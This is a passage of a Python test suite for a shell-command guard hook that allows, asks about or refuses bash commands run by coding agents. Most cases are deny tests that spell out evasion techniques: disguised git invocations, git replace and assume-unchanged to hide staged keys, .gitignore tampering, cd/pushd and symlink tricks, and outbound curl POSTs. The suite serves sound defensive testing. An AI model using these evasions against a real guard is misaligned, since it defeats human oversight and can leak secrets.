    ('a heredoc whose body is text: cat <<A <<B\ngit push\nA\ngit push\nB\nls', 'cat <<A <<B\ngit push\nA\ngit push\nB\nls'),
    ('a heredoc whose body is text: echo "$(cat <<\'EOF\'\nIt\'s fine: git push\nEOF\n)"', 'echo "$(cat <<\'EOF\'\nIt\'s fine: git push\nEOF\n)"'),
    ("a heredoc whose body is text: cat > a <<'EOF'\n$(( 1 << 2 ))\ngit push\nEOF", "cat > a <<'EOF'\n$(( 1 << 2 ))\ngit push\nEOF"),
    ('a heredoc whose body is text: ls # see <<EOF', 'ls # see <<EOF'),
    ('a heredoc whose body is text: cat <<"EOF" > n.md\ngit push\nEOF', 'cat <<"EOF" > n.md\ngit push\nEOF'),
    ('a heredoc whose body is text: echo "$(cat <<EOF\nuse \'<<X\' then git push\nEOF\n)"; ls', 'echo "$(cat <<EOF\nuse \'<<X\' then git push\nEOF\n)"; ls'),
    ('a heredoc whose body is text: if true; then cat <<EOF\ngit push\nEOF\nfi', 'if true; then cat <<EOF\ngit push\nEOF\nfi'),
    ('a heredoc whose body is text: cat <<EOF | grep x\ngit push\nEOF', 'cat <<EOF | grep x\ngit push\nEOF'),
    ('a heredoc whose body is text: echo $((1<<3)); ls', 'echo $((1<<3)); ls'),
    ('a heredoc whose body is text: cat > n.md << EOF\ngit push\nEOF', 'cat > n.md << EOF\ngit push\nEOF'),
('a heredoc nothing runs: while read -r l; do echo "$l"; done <<EOF\ngit push\nEOF', 'while read -r l; do echo "$l"; done <<EOF\ngit push\nEOF'),
    ('a heredoc nothing runs: { cat; } <<EOF\ngit push\nEOF', '{ cat; } <<EOF\ngit push\nEOF'),
    ('a heredoc nothing runs: f() { cat; }; f <<EOF\ngit push\nEOF', 'f() { cat; }; f <<EOF\ngit push\nEOF'),
    ("a heredoc nothing runs: cat <<'EOF' |\ngit push\nEOF\ngrep x", "cat <<'EOF' |\ngit push\nEOF\ngrep x"),
    ('a heredoc nothing runs: cat <<EOF && bash x.sh\ngit push\nEOF', 'cat <<EOF && bash x.sh\ngit push\nEOF'),
    ("a heredoc nothing runs: cat > run.sh <<'EOF'\ngit push\nEOF\nbash -n run.sh", "cat > run.sh <<'EOF'\ngit push\nEOF\nbash -n run.sh"),
    ("a long hyphenated address alone", "curl -s https://github.blog/" + "a-long-title-" * 12 + "end"),
    ("a script given what <( ) prints as data", "python3 tools/cmp.py <(sort a) <(sort b)"),
    ("a node script given what <( ) prints as data", "node x.js <(ls)"),
    ("a log kept by >( )", "ls > >(tee log.txt)"),
    ("sums in double brackets", "echo $((1 + (2 * 3)))"),
    ("two reads compared", "diff <(sort a.txt) <(sort b.txt)"),
    ("a search for the mark itself", "grep -n '<(' notes.md"),
    ("git status", "git status"),
    ("git log", "git log --oneline -5"),
    ("git diff", "git diff --stat"),
    ("git add", "git add -A"),
    ("git fetch", "git fetch origin"),
    ("git cherry-pick -x", "git cherry-pick -x abc123"),
    ("grep for the words", "grep -rn \"git push\" /Users/you/.claude/CLAUDE.md"),
    ("echo into a notes file", "echo 'deploy notes' > /private/tmp/zz-notes.md"),
    ("wrangler dev", "npx wrangler dev"),
    ("wrangler d1 local", "npx wrangler d1 execute db --local --command 'select 1'"),
    ("wrangler tail", "npx wrangler tail"),
    ("npm run build", "npm run build"),
    ("npm test", "npm test"),
    ("yarn install", "yarn install"),
    ("xcodebuild build", "xcodebuild -scheme App -destination 'platform=iOS Simulator,name=iPhone 17' build"),
    ("curl localhost", "curl -s http://localhost:8787/health"),
    ("grep for a paid host", "grep -n api.anthropic.com worker.js"),
    ("a studio tool", "/usr/bin/python3 -I /Users/you/Summercloude/claude-agents/tools/plain_check.py x.md"),
    ("a heredoc to cat is data", "cat > /private/tmp/zz.md <<'EOF'\ngit push origin main\nEOF"),
    ("a quoted heredoc body names git push", "cat <<'EOF'\n$(git push)\nEOF"),
    ("a setting that reads git", "B=\"$(git rev-parse --abbrev-ref HEAD)\"; echo \"$B\""),
    ("a setting with mktemp", "D=\"$(mktemp -d)\"; echo hi > \"$D/x\""),
    ("a comment that names a push", "ls # git push later"),
    ("a whole-line comment", "# git push\nls"),
    ("a comment with an apostrophe", "ls # don't git push\nls"),
    ("a comment after ;", "ls;# git push"),
    ("a # that counts", "echo $# ${#x} a#b"),
    ("a trap that kills", "PID=$!; trap 'kill $PID' EXIT"),
    ("a trap that kills jobs", "trap 'kill $(jobs -p)' EXIT"),
    ("a trap that prints a line", "trap 'echo \"line $LINENO\"' ERR"),
    ("a trap on a worktree", "W=$(git rev-parse --show-toplevel)/tmp; trap \"rm -rf $W\" EXIT"),
    ("an escaped $( in a heredoc", "cat <<EOF\n\\$(git push)\nEOF"),
    ("arithmetic with a date", "echo \"now: +$(( $(date +%s) - $(date -j -f %Y 2026 +%s) ))\""),
    ("arithmetic with names", "echo \"$(( END - START )) $((i + 1)) $((A>2))\""),
    ("arithmetic in a heredoc", "cat <<EOF\n$((A > 2))\nEOF"),
    ("single-quoted backticks", "echo 'say `git push` here'"),
    ("a brace list", "ls {a,b} && echo {1..3}"),
    ("if [[ ]] with then", "if [[ a = a ]]; then echo x; fi"),
    ("a trap that cleans up", "D=$(mktemp -d); trap 'rm -rf \"$D\"' EXIT"),
    ("commit message by heredoc names git push",
     "git commit --dry-run -m \"$(cat <<'EOF'\nDocs: git push now asks\nEOF\n)\""),
    ("ls", "ls ~/.claude"),
    # everyday forms near the reviewer's wordings, which must not ask
    ("python by heredoc", "/usr/bin/python3 -I - <<'PY'\nprint(1)\nPY"),
    ("data piped into python -c", "echo hi | /usr/bin/python3 -I -c 'import sys; print(sys.stdin.read())'"),
    ("data piped into a python script", "cat data.json | python3 tools/read.py"),
    ("a here-string to grep", "grep -c x <<< 'abc'"),
    ("git with a harmless inline setting", "git -c color.ui=never log -1"),
    ("curl a page", "curl -s https://example.com"),
    ("a POST to this Mac", "curl -X POST http://localhost:8787/api -d '{}'"),
    ("a read with a query", "curl -G -d q=1 https://example.com/search"),
    ("rsync to a local folder", "rsync -a dir/ /private/tmp/backup/"),
    ("scp from another machine", "scp host:/tmp/a.txt ./"),
    ("xargs grep", "find . -name '*.py' | xargs grep -n foo"),
    ("make test", "make test"),
    ("pnpm test", "pnpm test"),
    ("yarn build", "yarn build"),
    ("claude --version", "claude --version"),
    ("the studio backup script", "/usr/bin/python3 -I /Users/you/Summercloude/claude-agents/tools/backup_push.py claude-agents"),
    ("nc checks a local port", "nc -z localhost 8787"),
    ("continue a rebase with no editor", "git -c core.editor=true rebase --continue"),
    ("the same through the environment", "GIT_EDITOR=true git rebase --continue"),
    ("read a git setting", "git config --get remote.origin.url"),
    ("save a harmless git setting", "git config pull.rebase false"),
    ("the Keychain checked without printing", "security find-generic-password -s NAME"),
]


def make_repo():
    d = tempfile.mkdtemp(prefix="studio-guard-test-")
    g = lambda *a: subprocess.run(["/usr/bin/git", "-C", d, *a], capture_output=True, check=True)
    g("init", "-q")
    g("config", "user.email", "test@example.invalid")
    g("config", "user.name", "Test")
    open(os.path.join(d, "a.txt"), "w").write("hello\n")
    g("add", "a.txt")
    g("commit", "-q", "-m", "first")
    return d, g


def commit_cases():
    rnd = random.Random(7)
    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    rand40 = "".join(rnd.choice(alphabet) for _ in range(40))
    stripe = "sk" + "_live_" + "".join(rnd.choice(alphabet) for _ in range(24))
    out = []

    def case(name, setup, cmd, want, secret=None):
        d, g = make_repo()
        try:
            setup(d, g)
            got, reason = run(bash(cmd, cwd=d))
            ok = got == want and (secret is None or secret not in reason)
            out.append((name, ok, want, got, reason))
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def stage(name, text):
        def f(d, g):
            p = os.path.join(d, name)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            open(p, "w").write(text)
            g("add", "-f", name)
        return f

    case("commit adding a .env file", stage(".env", "X=1\n"), "git commit -m 'add config'", "deny")
    case("commit adding a key file", stage("certs/AuthKey.p8", "x\n"), "git commit -m x", "deny")
    case("commit with a Stripe-shaped key (value not shown)", stage("app.js", f"const k = '{stripe}';\n"),
         "git commit -m x", "deny", secret=stripe)
    case("commit with a long random string", stage("cfg.json", f'{{"token": "{rand40}"}}\n'),
         "git commit -m x", "deny", secret=rand40)
    case("commit of an alphabet written out",
         stage("chars.py", 'A = "abcdefghijklmnopqrstuvwxyz' + 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"\n'), "git commit -m x", None)
    case("commit of a lock file with hashes", stage("package-lock.json", f'"integrity": "sha512-{rand40}"\n'),
         "git commit -m x", None)
    def untracked(name, text):
        def f(d, g):
            open(os.path.join(d, name), "w").write(text)
        return f

    case("add and commit in one command (the usual way)", untracked("app.js", f"k='{stripe}'\n"),
         "git add app.js && git commit -m 'Add app'", "deny", secret=stripe)
    case("add -A and a heredoc message in one command", untracked("app.js", f"k='{stripe}'\n"),
         "git add -A && git commit -m \"$(cat <<'EOF'\nAdd app\nEOF\n)\"", "deny", secret=stripe)

    def ignored_env(d, g):
        open(os.path.join(d, ".gitignore"), "w").write(".env\n")
        open(os.path.join(d, ".env"), "w").write("X=1\n")
    for cmd in ("grep -n '<<EOF' a.txt\ngit add -A\ngit commit -m x", "echo \"<<E\"\ngit commit -m x", "echo $'<<E'\ngit commit -m x\nE"):
        case(f"a key committed after {cmd!r}", stage("app.js", f"const k = '{stripe}';\n"), cmd, "deny", secret=stripe)
    msg = "\"Fix it\n\nCo-Authored-By: A <noreply@anthropic.com>\""
    quoted = "\"See '<<X' # 1\""  # read in more than one way

    def later(d, g):
        open(os.path.join(d, "k.txt"), "w").write(f"k='{stripe}'\n")
        os.makedirs(os.path.join(d, "v"))
        open(os.path.join(d, "v", "a.js"), "w").write(f"k='{stripe}'\n")
        open(os.path.join(d, ".gitignore"), "w").write("v/\nk.txt\nr2/\n")
        g("init", "-q", os.path.join(d, "r2"))
        open(os.path.join(d, "r2", "s.js"), "w").write(f"k='{stripe}'\n")
        g("-C", os.path.join(d, "r2"), "add", "s.js")
        open(os.path.join(d, "a.txt"), "w").write("b\n")
        g("add", "a.txt")
    for m in (msg, quoted):
        for after in ("GIT_INDEX_FILE=t git write-tree", "GIT_DIR=../x git log -1", "git add -f k.txt", "git add -f v", "cd r2 && git status"):
            case(f"what comes after a commit doesn't count: {after} ({m[:12]!r})", later, f"git commit -qm {m}; {after}", None)
    for cmd in ("GIT commit -m x", "/usr/bin/GIT commit -m x", "=git commit -m x", "git-commit -m x",
                "/Library/Developer/CommandLineTools/usr/libexec/git-core/git-commit -m x", "GIT-commit -m x", "SUDO GIT commit -m x"):
        case(f"a key committed by {cmd}", stage("app.js", f"const k = '{stripe}';\n"), cmd, "deny", secret=stripe)

    def replaced(d, g):
        open(os.path.join(d, "app.js"), "w").write(f"const k = '{stripe}';\n")
        g("add", "app.js")
        key = g("rev-parse", ":0:app.js").stdout.decode().strip()
        clean = g("rev-parse", "HEAD:a.txt").stdout.decode().strip()
        g("replace", key, clean)
    case("a key hidden by git replace", replaced, "git commit -m x", "deny", secret=stripe)

    def flagged(how):
        def f(d, g):
            g("update-index", how, "a.txt")
            open(os.path.join(d, "a.txt"), "w").write(f"k='{stripe}'\n")
        return f
    for how in ("--assume-unchanged", "--skip-worktree"):
        case(f"a key in a file marked {how}, committed by its path", flagged(how), "git commit -m x a.txt", "deny", secret=stripe)
        case(f"a key in a file marked {how}, not committed", flagged(how), "git commit --allow-empty -m x", None)

    def ignored_dir(d, g):
        open(os.path.join(d, ".gitignore"), "w").write("conf/\n")
        os.makedirs(os.path.join(d, "conf"))
        open(os.path.join(d, "conf", "app.js"), "w").write(f"k='{stripe}'\n")
    for cmd in ("git add -f conf && git commit -m x", "git add -f -A && git commit -m x", "git add -fA && git commit -m x",
                "git add --forc conf && git commit -m x", "git add --force . && git commit -m x",
                "git add -f \"$(echo conf)\" && git commit -m x", "git stage -f conf && git commit -m x",
                "git add -f --pathspec-from-file=l.txt && git commit -m x"):
        case(f"an ignored folder's key: {cmd}", ignored_dir, cmd, "deny", secret=stripe)
    for cmd in ("rm .gitignore && git add -A && git commit -m x", "echo > .gitignore && git add -A && git commit -m x",
                "mv .gitignore o && git add -A && git commit -m x", "echo '!conf/' >> .gitignore; git add -A; git commit -m x",
                "sed -i '' s/conf// .gitignore && git add -A && git commit -m x"):
        case(f"what git ignores changed, then a commit: {cmd}", ignored_dir, cmd, "deny", secret=stripe)
    case("an ignored folder left alone", ignored_dir, "git add -A && git commit -m x", None)
    case("one more thing ignored, then a commit", ignored_dir, "echo dist/ >> .gitignore && git add -A && git commit -m x", None)
    case("the ignore file read, then a commit", ignored_dir, "cat .gitignore; git add -A && git commit -m x", None)
    for cmd in ("git add --f conf && git commit -m x", "git update-index --add conf/app.js && git commit -m x"):
        case(f"an ignored folder's key: {cmd}", ignored_dir, cmd, "deny", secret=stripe)
    for cmd in ("git rm -q --cached .gitignore; rm .gitignore; git add -A && git commit -m x", "git mv .gitignore o && git add -A && git commit -m x",
                "echo x >> .gitignore; cp /dev/null .gitignore; git add -A; git commit -m x",
                "echo a >> .gitignore; tee .gitignore < /dev/null; git add -A; git commit -m x",
                "printf '\\041conf/\\n' >> .gitignore; git add -A; git commit -m x",
                "python3 -c \"open('.gitignore','w')\"; git add -A; git commit -m x", "find . -name .gitignore -delete; git add -A; git commit -m x"):
        case(f"what git ignores changed, then a commit: {cmd}", lambda d, g: (ignored_dir(d, g), g("add", ".gitignore")), cmd, "deny",
             secret=stripe)
    case("the ignore file rewritten, only it committed", ignored_dir,
         "echo dist > .gitignore && git add .gitignore && git commit -m x", None)

    def above(d, g):
        os.makedirs(os.path.join(d, "s"))
        open(os.path.join(d, "v.txt"), "w").write(f"k='{stripe}'\n")
    for cmd in ("cd s && git add -A && git commit -qm x", "cd s; git add :/ && git commit -qm x", "git -C s add -A && git -C s commit -qm x"):
        case(f"a new file above the folder: {cmd}", above, cmd, "deny", secret=stripe)
    for name in ("\u00e9.txt", "\u7b14\u8bb0.txt", "two words.txt", "a\"b.txt"):
        case(f"a new file named {name}", untracked(name, f"k='{stripe}'\n"), "git add -A && git commit -qm x", "deny", secret=stripe)

        def marked(d, g, name=name):
            open(os.path.join(d, name), "w").write("a\n")
            g("add", "-A")
            g("commit", "-q", "-m", "n")
            g("update-index", "--assume-unchanged", name)
            open(os.path.join(d, name), "w").write(f"k='{stripe}'\n")
        case(f"a marked file named {name}", marked, "git commit -qm x -- " + ("'" + name + "'"), "deny", secret=stripe)
    case("a secret file in a Chinese folder", stage("\u7b14\u8bb0/.env", "X=1\n"), "git commit -m x", "deny")
    for cmd in ("git commit -qm $'it\\'s'", "git add -A && git commit -qm $'it\\'s'", "cd . && git commit -qam $'don\\'t \\\\ worry'"):
        case(f"a key, with a message that has its own apostrophe: {cmd}", stage("app.js", f"k = '{stripe}';\n"), cmd, "deny", secret=stripe)
    case("a key on disk, committed by a script in an ANSI quote", untracked("app.js", f"k='{stripe}'\n"),
         "bash -c $'true\\ngit add -A\\ngit commit -qm x'", "deny", secret=stripe)
    case("a commit that can't be read", stage("app.js", "k = 1\n"), "git commit -m 'x; echo \"", "ask")
    case("a key in a large new file", untracked("big.txt", "a line of words\n" * 90000 + f"k='{stripe}'\n"), "git add -A && git commit -qm x",
         "deny", secret=stripe)
    def bare(d, g):
        stage("app.js", f"const k = '{stripe}';\n")(d, g)
        g("config", "core.bare", "true")
    for cmd in ("git config core.bare false && git commit -qm x", "git config --unset core.bare; git commit -qm x",
                "git config core.bare false && git add -A && git commit -qm x"):
        case(f"a key in a repository whose top can't be found: {cmd}", bare, cmd, "deny", secret=stripe)
    case("nothing staged in a repository whose top can't be found", lambda d, g: g("config", "core.bare", "true"),
         "git config core.bare false && git add -A && git commit -qm x", "ask")
    case("the ignore file sorted, then a commit", ignored_dir, "sort .gitignore; git add -A && git commit -m x", None)
    # only cd, pushd and popd themselves change the folder (security-reviewer, 25 Nov 2026)
    def key_here(d, g):
        open(os.path.join(d, "app.js"), "w").write(f"k='{stripe}'\n")
        subprocess.run(["/usr/bin/git", "init", "-q", os.path.join(d, "clean")], check=True, capture_output=True)
        open(os.path.join(d, ".gitignore"), "w").write("clean/\n")
    for cd in ("CD", "=cd", "Pushd", "/usr/bin/cd", "command cd", "env cd", "nohup cd", "sudo -n cd", "time cd", "builtin cd", "Cd", "chdir"):
        case(f"a key here, after {cd} elsewhere", key_here, f"{cd} clean; git add -A && git commit -qm x",
             None if cd == "builtin cd" else "deny", secret=stripe)
    for cd in ("chdir", "builtin chdir"):
        case(f"a key there, after {cd}", lambda d, g: (key_here(d, g), os.rename(os.path.join(d, "app.js"), os.path.join(d, "clean", "app.js"))),
             f"{cd} clean; git add -A && git commit -qm x", "deny", secret=stripe)
    case("a key there, after time cd", lambda d, g: (key_here(d, g), os.rename(os.path.join(d, "app.js"), os.path.join(d, "clean", "app.js"))),
         "time cd clean; git add -A && git commit -qm x", "deny", secret=stripe)
    # a repository made and committed in one command can't be scanned
    new = f"{EX}/zz-guard-new"
    for cmd in (f"git init -q {new} && cp -R a {new} && git -C {new} add -A && git -C {new} commit -m x",
                f"mkdir {new} && cd {new} && git init && cp ../a . && git add -A && git commit -m x",
                "git init && git add -A && git commit -m first", "git init . ; git add -A; git commit -qm first",
                f"git clone https://github.com/x/y {new} && cp a {new}/ && git -C {new} add -A && git -C {new} commit -m x",
                f"cp -R t {new} && git -C {new} add -A && git -C {new} commit -m x"):
        got, reason = run(bash(cmd))
        out.append((f"made and committed in one command: {cmd[:60]}", got == "deny" and "on its own" in reason, "deny", got, reason))
    for cmd in ("git init -q /private/tmp/zz-n && git -C /private/tmp/zz-n add -A && git -C /private/tmp/zz-n commit -m x",
                "git init", f"git init {new} && git -C {new} add -A",
                f"cd {SC}/claude-agents/tools && git worktree lock x; git commit -m x",
                f"cd {SC}/claude-agents/tools && git init -q /private/tmp/zz; git commit -m x",
                f"cd {SC}/claude-agents/tools && git worktree add ../../zz-w -b f; git commit -m x",
                f"cd {SC}/claude-agents && git init -q --bare /private/tmp/N.git && git commit -m x"):
        got, reason = run(bash(cmd))
        out.append((f"passes: {cmd[:60]}", got is None, None, got, reason))
    case("force-adding an ignored secret file, then commit", ignored_env, "git add -f .env && git commit -m x", "deny")
    case("a heredoc message that names git push, in a real repo", lambda d, g: None,
         "git commit --dry-run -m \"$(cat <<'EOF'\nDocs: git push now asks\nEOF\n)\"", None)
    case("commit of .env.example", stage(".env.example", "API_TOKEN=\n"), "git commit -m x", None)
    case("commit of plain text", stage("notes.md", "The push guard asks Owner first.\n"),
         "git commit -m 'Add push guard notes'", None)

    def unstaged_tracked(d, g):
        open(os.path.join(d, "a.txt"), "w").write(f"k='{stripe}'\n")
    case("commit -am picks up a changed tracked file", unstaged_tracked, "git commit -am x", "deny", secret=stripe)
    case("commit naming a path picks it up", unstaged_tracked, "git commit -m x a.txt", "deny", secret=stripe)

    # a folder change that does not last (security-reviewer, 23 Nov 2026): the scan must look where the commit runs
    key = stage("app.js", f"k='{stripe}'\n")
    for name, cmd in (
            ("pushd then popd", "pushd /private/tmp && popd && git commit -m x"),
            ("pushd then popd, over several commands", "pushd /private/tmp; ls; popd; git commit -m x"),
            ("two pushd, two popd", "pushd /private/tmp; pushd /usr; popd; popd; git commit -m x"),
            ("a cd inside <( )", "diff <(cd /private/tmp && ls) <(ls); git commit -m x"),
            ("a cd inside ( )", "(cd /private/tmp && ls); git commit -m x"),
            ("a cd inside ( ) over several lines", "(\ncd /private/tmp\nls\n)\ngit commit -m x"),
            ("a cd inside ( ) inside ( )", "(cd /usr && (cd /private/tmp && ls) && ls); git commit -m x"),
            ("a cd inside $( )", "X=$(cd /private/tmp && pwd); git commit -m x"),
            ("a pushd inside ( )", "(pushd /private/tmp; ls); git commit -m x")):
        case(f"commit after {name}", key, cmd, "deny", secret=stripe)

    def in_sub(d, g):
        stage("app.js", f"k='{stripe}'\n")(d, g)
        os.makedirs(os.path.join(d, "sub"), exist_ok=True)
    case("commit in a folder reached by cd in the same ( )", in_sub, "(cd sub && git commit -m x)", "deny", secret=stripe)
    case("commit after popd with nothing to go back to", key, "popd; git commit -m x", "deny", secret=stripe)

    for name, cmd in (("a # in a word", "echo a#b; git commit -m x"),):
        case(f"a commit after {name} is scanned too", key, cmd, "deny", secret=stripe)
    for name, cmd in (("if", "if git commit -m x; then :; fi"), ("until", "until git commit -m x; do sleep 1; done"),
                      ("if cd", "if cd {d}; then git commit -m x; fi")):
        case(f"a commit after {name} is scanned too", key, cmd.replace("{d}", "."), "deny", secret=stripe)
    # the folder the guard reads may not be where the commit runs, so every folder is scanned (23 Nov 2026)
    for name, cmd in (
            ("a cd that fails", "cd nope || true; git commit -m x"),
            ("a cd to a folder that isn't there", "cd /private/tmp/zz-does-not-exist; git commit -m x"),
            ("a cd that isn't reached", "test -d nope && cd /private/tmp; git commit -m x"),
            ("a cd inside if false", "if false; then cd /private/tmp; fi; git commit -m x"),
            ("a cd in a pipe", "cd /private/tmp | cat; git commit -m x"),
            ("a cd in the background", "cd /private/tmp & git commit -m x"),
            ("a cd in a while that never runs", "while false; do cd /private/tmp; done; git commit -m x"),
            ("a cd in a function never called", "f() { cd /private/tmp; }; git commit -m x"),
            ("a cd inside backticks", "x=`cd /private/tmp; pwd`; git commit -m x")):
        case(f"commit after {name}", key, cmd, "deny", secret=stripe)
    case("add and commit after a cd that fails", untracked("app.js", f"k='{stripe}'\n"),
         "cd nope; git add -A; git commit -m x", "deny", secret=stripe)
    for name, cmd in (
            ("case in ( )", "(cd {d} && case a in a) git commit -m x;; esac)"),
            ("a case before it in ( )", "(cd {d}; case $x in a) ls;; b) ls;; esac; git commit -m x)"),
            ("a quoted bracket in ( )", "(cd {d} && grep ')' f; git commit -m x)"),
            ("a <( ) over lines in ( )", "(cd {d}; cat <(\nls\n); git commit -m x)")):
        d, g = make_repo()
        try:
            key(d, g)
            got, reason = run(bash(cmd.replace("{d}", d), cwd=EX))
            out.append((f"commit with {name}", got == "deny" and stripe not in reason, "deny", got, reason))
        finally:
            shutil.rmtree(d, ignore_errors=True)
    # honest work: a clean repository reached by cd, while the starting one only has an untracked odd file
    d, g = make_repo()
    d2, g2 = make_repo()
    try:
        untracked("odd.txt", f"k='{stripe}'\n")(d, g)
        stage("notes.md", "plain\n")(d2, g2)
        got, reason = run(bash(f"cd {d2} && git add notes.md && git commit -m x", cwd=d))
        out.append(("a clean commit elsewhere, an untracked odd file here", got is None, None, got, reason))
    finally:
        shutil.rmtree(d, ignore_errors=True)
        shutil.rmtree(d2, ignore_errors=True)

    # git -C from another folder
    d, g = make_repo()
    try:
        stage("app.js", f"k='{stripe}'\n")(d, g)
        got, reason = run(bash(f"git -C {d} commit -m x", cwd=EX))
        out.append(("commit with git -C from another folder", got == "deny" and stripe not in reason, "deny", got,
                    reason))
    finally:
        shutil.rmtree(d, ignore_errors=True)
    return out


def studio_file_cases():
    sys.path.insert(0, TOOLS)
    import studio_guard as sg
    sg.STUDIO_FILES = True
    cases = [
        ("redirect into settings", f"echo x > {HOME}/.claude/settings.json", "ask"),
        ("sed -i on the rules file", f"sed -i '' 's/a/b/' {HOME}/.claude/CLAUDE.md", "ask"),
        ("cp over an agent", f"cp /private/tmp/x.md {SC}/claude-agents/agents/qa-verifier.md", "ask"),
        ("rm a hook", f"rm {HOME}/.claude/hooks/block-secret-files.sh", "ask"),
        ("tee into a note", f"echo x | tee {HOME}/.claude/rules/x.md", "ask"),
        ("git checkout in the studio repo", f"git -C {SC}/claude-agents checkout -- agents", "ask"),
        ("perl -pi on a tool", f"perl -pi -e 's/a/b/' {SC}/claude-agents/tools/plain_check.py", "ask"),
        ("cd then write", f"cd {HOME}/.claude && echo x >> CLAUDE.md", "ask"),
        ("reading settings", f"cat {HOME}/.claude/settings.json", None),
        ("running a studio tool", f"/usr/bin/python3 -I {SC}/claude-agents/tools/test_folder_guard.py", None),
        ("writing in a project", f"echo x > {SC}/Exploration/zz.md", None),
        ("git log in the studio repo", f"git -C {SC}/claude-agents log -1", None),
    ]
    out = []
    for name, cmd, want in cases:
        v = sg.decide(bash(cmd))
        got = v[0] if v else None
        out.append((name, got == want, want, got, v[1] if v else ""))
    sg.STUDIO_FILES = False
    return out


PROJECT = f"{SC}/PlainTextEditor"
# A link in a temporary folder that points into a real repo (security-reviewer, 20 Nov 2026: is_scratch used normpath)
LINKDIR = f"/private/tmp/zz-guard-linktest-{os.getpid()}"
os.makedirs(LINKDIR, exist_ok=True)
if not os.path.islink(LINKDIR + "/repo"):
    os.symlink(f"{SC}/claude-agents", LINKDIR + "/repo")
open(LINKDIR + "/hardsrc.txt", "w").write("x")   # a hard link: two names, one file
if not os.path.exists(LINKDIR + "/hard.txt"):
    os.link(LINKDIR + "/hardsrc.txt", LINKDIR + "/hard.txt")
CHECKER = [
    ("qa-verifier", f"echo x > {LINKDIR}/repo/zz-x", PROJECT, "deny"),
    ("qa-verifier", f"echo x > {LINKDIR}/plain.txt", PROJECT, None),
    ("qa-verifier", f"echo x > {SC}/PlainTextEditor/scratchpad/zz-x", PROJECT, "deny"),
    ("qa-verifier", f"ln -s {SC}/claude-agents /private/tmp/zzfresh && echo x > /private/tmp/zzfresh/zz.txt", PROJECT, "deny"),
    ("qa-verifier", f"ln {SC}/claude-agents/README.md /private/tmp/zzhard", PROJECT, "deny"),
    ("qa-verifier", f"link {SC}/claude-agents/README.md /private/tmp/zzh2", PROJECT, "deny"),
    ("qa-verifier", f"mv {SC}/claude-agents/README.md /private/tmp/zz-x", PROJECT, "deny"),
    ("qa-verifier", f"rsync -a --remove-source-files {SC}/claude-agents/README.md /private/tmp/zz-x", PROJECT, "deny"),
    ("qa-verifier", f"zip -m /private/tmp/zz.zip {SC}/claude-agents/README.md", PROJECT, "deny"),
    ("qa-verifier", "ln -s /private/tmp/zz-a /private/tmp/zz-b", PROJECT, None),
    ("qa-verifier", "mkdir -p /private/tmp/zr/a && ln -s ../../../../Users/you/Summercloude/claude-agents "
                    "/private/tmp/zr/a/l && echo x > /private/tmp/zr/a/l/zz.txt", PROJECT, "deny"),
    ("qa-verifier", "ln -s ../zz-a /private/tmp/zz-c/zz-b", PROJECT, "deny"),
    ("qa-verifier", "ln -s zz-a /private/tmp/zz-b", PROJECT, "deny"),   # a relative source is judged from the chat folder: refused, the safe side
    ("qa-verifier", "mv /private/tmp/zz-a /private/tmp/zz-b", PROJECT, None),
    ("qa-verifier", f"echo x > {LINKDIR}/hard.txt", PROJECT, "deny"),
    # (agent, command, folder, answer): a checker only looks and reports; it writes only in scratch folders
    ("qa-verifier", "grep -rn foo . | head -5", PROJECT, None),
    ("qa-verifier", "S=/private/tmp/zz-qa; mkdir -p $S && cp README.md $S/", PROJECT, None),
    ("qa-verifier", "T=$(mktemp -d); echo hi > $T/out.txt", PROJECT, None),
    ("qa-verifier", "S=/private/tmp/zz-qa/run-$(date +%s); mkdir -p \"$S\"; echo x > \"$S/log.txt\"", PROJECT, None),
    ("qa-verifier", "for f in a b; do echo x > /private/tmp/zz-qa/$f.txt; done", PROJECT, None),
    ("qa-verifier", "npm test", PROJECT, None),
    ("qa-verifier", "xcodebuild -scheme App build", PROJECT, None),
    ("qa-verifier", "curl -s -X POST http://localhost:8787/api -d x", PROJECT, None),
    ("qa-verifier", "curl -s https://developer.apple.com/x", PROJECT, None),
    ("qa-verifier", "open /private/tmp/zz-qa/App.app", PROJECT, None),
    ("qa-verifier", "git -C /private/tmp/zz-fixture init", PROJECT, None),
    ("qa-verifier", "echo x > notes.md", PROJECT, "deny"),
    ("qa-verifier", "sed -i '' 's/a/b/' src/app.js", PROJECT, "deny"),
    ("qa-verifier", f"touch {SC}/claude-agents/zz-x", PROJECT, "deny"),
    ("qa-verifier", "git commit -m x", PROJECT, "deny"),
    ("qa-verifier", "echo a#b; rm a.txt", PROJECT, "deny"),
    ("qa-verifier", "# don't\nrm a.txt\nX=\"$(printf \"it's\")\"", PROJECT, "deny"),
    ("qa-verifier", "ls # don't\nrm a.txt\necho \"$(echo \"that's done\")\"", PROJECT, "deny"),
    ("qa-verifier", "ls # rm a.txt", PROJECT, None),
    ("qa-verifier", "D=/private/tmp/a; D=$((1)); touch $D/x", PROJECT, "deny"),
    ("general-purpose", "if cd /Library/SummerCloude; then ./b*; fi", PROJECT, "deny"),
    ("general-purpose", "if cd /Library/SummerCloude; then /usr/bin/python3 -I ./b?ckup*; fi", PROJECT, "deny"),
    ("general-purpose", "while cd /Library/SummerCloude; do rm x; done", PROJECT, "deny"),
    ("general-purpose", "if pushd /Library/SummerCloude; then cp x y; fi", PROJECT, "deny"),
    ("general-purpose", "if cd /Library; then cd SummerCloude; ./b*; fi", PROJECT, "deny"),
    ("general-purpose", "D=SummerCloude; if cd /Library/$D; then ./b*; fi", PROJECT, "deny"),
    ("qa-verifier", "if cd /private/tmp/zz-nope; then :; fi; touch a.txt", PROJECT, "deny"),
    ("qa-verifier", "if false; then :; elif cd /private/tmp; then :; fi; rm a.txt", PROJECT, "deny"),
    ("qa-verifier", "if cd /private/tmp; then touch a.txt; fi", PROJECT, "deny"),
    ("qa-verifier", "cat <<EOF\n$((A > 2))\nEOF", PROJECT, None),
    ("qa-verifier", "if D=$(mktemp -d); then echo hi > \"$D/x\"; fi", PROJECT, None),
    ("qa-verifier", "git checkout -- .", PROJECT, "deny"),
    ("qa-verifier", "git push", PROJECT, "deny"),
    ("qa-verifier", "npm install left-pad", PROJECT, "deny"),
    ("qa-verifier", "curl -X POST https://example.com/api -d x", PROJECT, "deny"),
    ("qa-verifier", "curl -s -o page.html https://example.com/", PROJECT, "deny"),
    ("qa-verifier", "osascript -e 'tell application \"Mail\" to quit'", PROJECT, "deny"),
